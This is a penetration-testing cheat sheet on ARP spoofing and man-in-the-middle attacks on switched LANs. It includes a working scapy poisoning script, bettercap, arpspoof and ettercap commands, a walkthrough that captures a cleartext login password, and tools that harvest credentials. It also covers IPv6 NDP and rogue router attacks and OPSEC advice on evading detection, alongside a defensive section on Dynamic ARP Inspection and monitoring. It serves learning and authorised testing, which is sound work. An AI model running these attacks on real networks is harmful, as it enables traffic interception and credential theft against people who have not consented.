# ARP Spoofing (ARP Poisoning)

Forcing a victim to cache *your* MAC for someone else's IP, so their traffic flows
through you (MITM) on a switched LAN. The foundation most on-path attacks build on.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · lab setup · tools · walkthrough (capture a login) · IPv6 ·
detection & defense · advanced.

---

## How it works

ARP maps IP→MAC inside a broadcast domain, and hosts cache **any** reply they hear
— solicited or not, because ARP has no authentication.

```text
Normal:    victim asks "who has 192.168.56.1?"  -> gateway: "me, 00:1a:2b:aa:bb:cc"
Poisoned:  you repeatedly send  "192.168.56.1 is at <your-MAC>"   to the victim
           and                  "192.168.56.20 is at <your-MAC>"  to the gateway
           -> both cache you -> you relay (and can read/alter) everything between them
```

Two consequences shape the whole attack:
- Caches **expire** (seconds–minutes), so poisoning must be *continuous* — tools re-send on a timer.
- You must **forward** packets or you just black-hole the victim (a DoS, and a giveaway).

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

## Lab setup

```text
Attacker (Kali)  eth0  192.168.56.10  <your-MAC>
Victim           192.168.56.20
Gateway          192.168.56.1
```

## Tools

**bettercap** (interactive, recommended):

```bash
sudo bettercap -iface eth0
net.probe on                           # discover hosts -> net.show
set arp.spoof.targets 192.168.56.20    # omit = whole subnet (loud)
set arp.spoof.fullduplex true          # poison victim AND gateway
arp.spoof on ; net.sniff on
arp.spoof off                          # ALWAYS restore on exit (heals caches)
```

**arpspoof** (minimal, scriptable — Ctrl+C re-broadcasts correct mappings):

```bash
sudo arpspoof -i eth0 -t 192.168.56.20 192.168.56.1
sudo arpspoof -i eth0 -t 192.168.56.1 192.168.56.20   # second direction = full MITM
```

**ettercap**: `sudo ettercap -T -q -i eth0 -M arp:remote /192.168.56.20// /192.168.56.1//`
(plugins: `-P dns_spoof`, `-P chk_poison`, `-P repoison_arp`).

**scapy** (full control + clean restore):

```python
# arp_poison.py — sudo python3 arp_poison.py
from scapy.all import ARP, send, getmacbyip
import time, sys
v, g = "192.168.56.20", "192.168.56.1"
vm, gm = getmacbyip(v), getmacbyip(g)
try:
    while True:
        send(ARP(op=2, pdst=v, hwdst=vm, psrc=g), verbose=0)   # tell victim: ".1 is me"
        send(ARP(op=2, pdst=g, hwdst=gm, psrc=v), verbose=0)   # tell gw: ".20 is me"
        time.sleep(2)
except KeyboardInterrupt:                                      # restore truth
    send(ARP(op=2, pdst=v, hwdst=vm, psrc=g, hwsrc=gm), count=3, verbose=0)
    send(ARP(op=2, pdst=g, hwdst=gm, psrc=v, hwsrc=vm), count=3, verbose=0); sys.exit()
```

---

## Walkthrough — MITM a victim and capture a cleartext login

**1. Enable forwarding, start bettercap, find the victim:**

```bash
$ sudo sysctl -w net.ipv4.ip_forward=1
$ sudo bettercap -iface eth0
192.168.56.0/24 > net.probe on
192.168.56.0/24 > net.show
┌────────────────┬───────────────────┬──────────────────────┐
│ IP             │ MAC               │ Name                 │
├────────────────┼───────────────────┼──────────────────────┤
│ 192.168.56.1   │ 00:1a:2b:aa:bb:cc │ gateway              │
│ 192.168.56.20  │ b8:27:eb:1a:2b:3c │ victim               │
└────────────────┴───────────────────┴──────────────────────┘
```

**2. Poison and sniff:**

```bash
> set arp.spoof.targets 192.168.56.20
> set arp.spoof.fullduplex true
> arp.spoof on
[sys.log] arp.spoof poisoning 192.168.56.20 (and the gateway)
> net.sniff on
```

**3. Confirm from the victim side** (its ARP cache now points `.1` at you):

```bash
victim$ arp -a
gateway (192.168.56.1) at 00:0c:29:ab:cd:ef [ether] on eth0   # <- YOUR MAC, not the gateway's
```

**4. Victim logs into a cleartext (HTTP/FTP) service — you see it:**

```text
[net.sniff.http] 192.168.56.20 > http://intranet.lab/login POST
                 username=jsmith&password=Spring2026!
```

**5. Restore cleanly:**

```bash
> arp.spoof off          # re-sends correct ARP so caches heal — do NOT just quit
```

**Reality check:** HTTPS + HSTS means you see TLS, not plaintext; sslstrip-style
downgrade largely fails against preloaded sites. The payoff today is cleartext
protocols, traffic analysis, and feeding auth into relays (see **LLMNR/NBT-NS**).

Harvest helpers once in the middle:

```bash
sudo tcpdump -i eth0 -w mitm.pcap        # keep for later
sudo net-creds -i eth0                   # auto-extract creds
sudo python3 -m pcredz -i eth0           # NTLM/Kerberos/SNMP/HTTP creds
```

---

## IPv6 — no ARP, so poison NDP/SLAAC

Dual-stack LANs often leave IPv6 unmonitored:

```bash
sudo parasite6 eth0                    # THC-IPv6: NDP spoof (the "arpspoof of v6")
sudo fake_router6 eth0 2001:db8::/64   # rogue Router Advertisement -> become default route
sudo mitm6 -d lab.local                # answer DHCPv6 + become DNS (pairs with NTLM relay)
```

Defense: RA Guard, DHCPv6 Guard, ND Inspection; don't leave IPv6 enabled-but-ignored.

## Detection & defense (blue team)

```text
Dynamic ARP Inspection  switch drops ARP that doesn't match DHCP-snooping bindings (primary fix)
DHCP snooping           builds the MAC/IP/port table DAI needs
Static ARP              pin critical hosts: arp -s 192.168.56.1 00:1a:2b:aa:bb:cc
Port security + PVLAN   cap MACs/port; isolate hosts so they can't ARP each other
Encrypt everything      HTTPS/HSTS, SSH, VPN -> MITM sees ciphertext
Monitor                 arpwatch/arpalert/XArp on IP->MAC changes; Wireshark flags "duplicate use of IP"
```

Cisco DAI + snooping:

```text
ip dhcp snooping
ip dhcp snooping vlan 10
interface Gi0/1
 ip dhcp snooping trust            # uplink only
ip arp inspection vlan 10
ip arp inspection validate src-mac dst-mac ip
```

What a defender sees during the walkthrough: `arpwatch` emails "flip flop
192.168.56.1 00:0c:29:ab:cd:ef (was 00:1a:2b:aa:bb:cc)" the moment you poison.

---

# Advanced

## OPSEC

```text
- Poison ONE victim, one direction where you can; full-subnet fullduplex is loud and brittle.
- Keep ip_forward on or you DoS the victim and get noticed.
- Restore on exit (bettercap arp.spoof off / arpspoof Ctrl+C / scapy restore) — a black-holed
  subnet is the fastest way to get caught.
- DAI, static ARP, and duplicate-IP alerts are what trip you. Rehearse your noise in a lab.
```

## Scripted MITM (bettercap caplet)

```bash
# /root/mitm.cap
set arp.spoof.targets 192.168.56.20
set arp.spoof.fullduplex true
arp.spoof on
set net.sniff.filter "tcp port 80 or tcp port 21 or tcp port 110"
net.sniff on
# sudo bettercap -iface eth0 -caplet /root/mitm.cap
```

## What MITM unlocks

Reading/altering flows: cleartext injection, downgrade attempts, DNS spoofing on
top (**DNS Spoofing**), and teeing captured auth into relays (**LLMNR/NBT-NS/mDNS
Poisoning** → **Active Directory**). TCP session hijack (seq/ack takeover) is the
on-path cousin of **IP Spoofing**.

> Layer-2 CAM/VLAN/STP attacks → **MAC Flooding & Layer-2 Attacks**.

---

<div align="center">

**Author | Gresa Hisa**

</div>
